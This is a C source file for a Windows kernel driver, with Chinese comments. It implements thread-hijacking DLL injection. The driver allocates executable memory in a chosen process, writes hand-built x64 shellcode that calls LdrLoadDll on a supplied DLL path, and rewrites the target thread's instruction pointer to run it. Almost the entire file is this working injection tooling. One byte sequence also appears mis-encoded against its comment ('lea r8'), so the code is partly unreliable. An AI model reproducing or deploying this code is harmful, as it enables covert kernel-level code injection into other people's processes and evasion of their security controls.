// khijack.c - 内核线程劫持注入（改 RIP 指向 shellcode → 执行 → 自释放 → 恢复）
#include "common.h"

// x64 shellcode：调 LdrLoadDll(path) 后跳回原 RIP 继续执行
// 布局：[shellcode][DLL 路径]，shellcode 里 jmp 回原始 RIP。
// 由于要"执行完恢复原 RIP"，用 jmp 原 RIP（不返回），栈上压原 RIP 后 ret。
static SIZE_T BuildHijackShellcode(ULONG64 ldrLoadDll, ULONG64 pathAddr, USHORT pathLenBytes, ULONG64 originalRip, PUCHAR outBuf)
{
    PUCHAR p = outBuf;
    // 保存所有易失寄存器（x64 调用约定，被调函数可破坏 rcx/rdx/r8/r9/r10/r11/rax）
    *p++ = 0x50;                                                              // push rax
    *p++ = 0x51;                                                              // push rcx
    *p++ = 0x52;                                                              // push rdx
    *p++ = 0x41; *p++ = 0x50;                                                 // push r8
    *p++ = 0x41; *p++ = 0x51;                                                 // push r9
    *p++ = 0x41; *p++ = 0x52;                                                 // push r10
    *p++ = 0x41; *p++ = 0x53;                                                 // push r11

    // sub rsp,0x28（影子空间 + 栈对齐）
    *p++ = 0x48; *p++ = 0x83; *p++ = 0xEC; *p++ = 0x28;

    // 构造 UNICODE_STRING 于栈上：mov word [rsp+0x30], pathLenBytes
    *p++ = 0x66; *p++ = 0xC7; *p++ = 0x44; *p++ = 0x24; *p++ = 0x30;
    *(USHORT*)p = pathLenBytes; p += 2;
    *p++ = 0x66; *p++ = 0xC7; *p++ = 0x44; *p++ = 0x24; *p++ = 0x32;
    *(USHORT*)p = (USHORT)(pathLenBytes + sizeof(WCHAR)); p += 2;
    // mov rax, pathAddr; mov [rsp+0x38], rax  (UNICODE_STRING.Buffer 在 offset 0x08)
    *p++ = 0x48; *p++ = 0xB8; *(ULONG64*)p = pathAddr; p += 8;
    *p++ = 0x48; *p++ = 0x89; *p++ = 0x44; *p++ = 0x24; *p++ = 0x38;

    // LdrLoadDll(NULL, 0, &us, &module)
    *p++ = 0x48; *p++ = 0x33; *p++ = 0xC9;                                     // xor rcx,rcx
    *p++ = 0x48; *p++ = 0x33; *p++ = 0xD2;                                     // xor rdx,rdx
    *p++ = 0x48; *p++ = 0x8D; *p++ = 0x4C; *p++ = 0x24; *p++ = 0x30;           // lea r8,[rsp+0x30]
    *p++ = 0x4C; *p++ = 0x8D; *p++ = 0x4C; *p++ = 0x24; *p++ = 0x40;           // lea r9,[rsp+0x40]
    *p++ = 0x48; *p++ = 0xB8; *(ULONG64*)p = ldrLoadDll; p += 8;               // mov rax, ldrLoadDll
    *p++ = 0xFF; *p++ = 0xD0;                                                   // call rax

    // 恢复栈
    *p++ = 0x48; *p++ = 0x83; *p++ = 0xC4; *p++ = 0x28;

    // 恢复易失寄存器
    *p++ = 0x41; *p++ = 0x5B;                                                   // pop r11
    *p++ = 0x41; *p++ = 0x5A;                                                   // pop r10
    *p++ = 0x41; *p++ = 0x59;                                                   // pop r9
    *p++ = 0x41; *p++ = 0x58;                                                   // pop r8
    *p++ = 0x5A;                                                                // pop rdx
    *p++ = 0x59;                                                                // pop rcx
    *p++ = 0x58;                                                                // pop rax

    // 跳回原 RIP（治本：不再自释放 shellcode 所在内存）。
    // 原实现在此处 VirtualFree(selfBase, MEM_RELEASE) 释放了 shellcode 自身所在页，
    // 随后的 ret 指令位于已释放页，MEM_RELEASE 后该页可能被立即取消映射，
    // CPU 取 ret 操作码触发页错误 → 访问违规 → 目标进程崩溃（反复蓝屏/崩溃根因之一）。
    // 治本：shellcode 内存随目标进程退出自然回收，牺牲少量残留换取绝对稳定。
    *p++ = 0x48; *p++ = 0xB8; *(ULONG64*)p = originalRip; p += 8;               // mov rax, originalRip
    *p++ = 0xFF; *p++ = 0xE0;                                                   // jmp rax

    return (SIZE_T)(p - outBuf);
}

NTSTATUS KernelThreadHijack(PVOID rawReq)
{
    PKERNEL_THREAD_HIJACK_REQ req = (PKERNEL_THREAD_HIJACK_REQ)rawReq;
    if (req->ldrLoadDll >= 0xFFFF800000000000ULL)
        return STATUS_INVALID_PARAMETER;

    SIZE_T pathLen = 0;
    while (pathLen < 260 && req->path[pathLen] != L'\0') pathLen++;
    if (pathLen == 0 || pathLen >= 260) return STATUS_INVALID_PARAMETER;
    SIZE_T pathBytes = (pathLen + 1) * sizeof(WCHAR);

    // 找目标进程 + 线程
    PEPROCESS proc = NULL;
    NTSTATUS st = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)req->pid, &proc);
    if (!NT_SUCCESS(st)) return st;
    PETHREAD thread = NULL;
    st = PsLookupThreadByThreadId((HANDLE)(ULONG_PTR)req->tid, &thread);
    if (!NT_SUCCESS(st)) { ObDereferenceObject(proc); return st; }

    KAPC_STATE apcState;
    KeStackAttachProcess(proc, &apcState);

    // 1. 在目标进程分配可执行内存：[shellcode][路径]
    SIZE_T regionSize = 0x400 + pathBytes + 0x100;
    PVOID scBase = NULL;
    st = ZwAllocateVirtualMemory(ZwCurrentProcess(), &scBase, 0, &regionSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!NT_SUCCESS(st)) { KeUnstackDetachProcess(&apcState); ObDereferenceObject(thread); ObDereferenceObject(proc); return st; }

    ULONG64 pathAddr = (ULONG64)(ULONG_PTR)scBase + 0x400;

    // 2. 读线程用户态上下文（PsGetContextThread 内部有线程同步，无需显式挂起）
    CONTEXT ctx = { 0 };
    ctx.ContextFlags = CONTEXT_CONTROL;   // 只要 Rip/Rsp（控制寄存器）
    NTSTATUS ctxSt = PsGetContextThread(thread, &ctx, UserMode);
    if (!NT_SUCCESS(ctxSt))
    {
        PVOID fb = scBase; SIZE_T fs = 0;
        ZwFreeVirtualMemory(ZwCurrentProcess(), &fb, &fs, MEM_RELEASE);
        KeUnstackDetachProcess(&apcState);
        ObDereferenceObject(thread);
        ObDereferenceObject(proc);
        return ctxSt;
    }

    ULONG64 originalRip = ctx.Rip;

    // 3. 写 shellcode + 路径（治本：不自释放，避免 MEM_RELEASE 后取指令崩溃）
    UCHAR sc[0x400];
    SIZE_T scLen = BuildHijackShellcode(req->ldrLoadDll, pathAddr, (USHORT)(pathBytes - sizeof(WCHAR)), originalRip, sc);
    __try
    {
        RtlCopyMemory(scBase, sc, scLen);
        RtlCopyMemory((PUCHAR)scBase + 0x400, req->path, pathBytes);
    }
    __except (EXCEPTION_EXECUTE_HANDLER)
    {
        PVOID fb = scBase; SIZE_T fs = 0;
        ZwFreeVirtualMemory(ZwCurrentProcess(), &fb, &fs, MEM_RELEASE);
        KeUnstackDetachProcess(&apcState);
        ObDereferenceObject(thread);
        ObDereferenceObject(proc);
        return STATUS_ACCESS_VIOLATION;
    }

    // 4. W→X
    {
        PVOID base = scBase;
        SIZE_T region = regionSize;
        ULONG oldProt = 0;
        st = ZwProtectVirtualMemory(ZwCurrentProcess(), &base, &region, PAGE_EXECUTE_READ, &oldProt);
    }
    if (!NT_SUCCESS(st))
    {
        PVOID fb = scBase; SIZE_T fs = 0;
        ZwFreeVirtualMemory(ZwCurrentProcess(), &fb, &fs, MEM_RELEASE);
        KeUnstackDetachProcess(&apcState);
        ObDereferenceObject(thread);
        ObDereferenceObject(proc);
        return st;
    }

    // 5. 改 RIP 指向 shellcode（线程恢复调度后即执行 shellcode，末尾 jmp 回原 RIP）
    ctx.Rip = (ULONG64)(ULONG_PTR)scBase;
    ctxSt = PsSetContextThread(thread, &ctx, UserMode);

    if (!NT_SUCCESS(ctxSt))
    {
        PVOID fb = scBase; SIZE_T fs = 0;
        ZwFreeVirtualMemory(ZwCurrentProcess(), &fb, &fs, MEM_RELEASE);
    }

    KeUnstackDetachProcess(&apcState);
    ObDereferenceObject(thread);
    ObDereferenceObject(proc);
    DBG_PRINT("[ReceiptDriver] 内核线程劫持 PID=%llu TID=%llu shellcode=0x%p\n", req->pid, req->tid, scBase);
    return STATUS_SUCCESS;
}
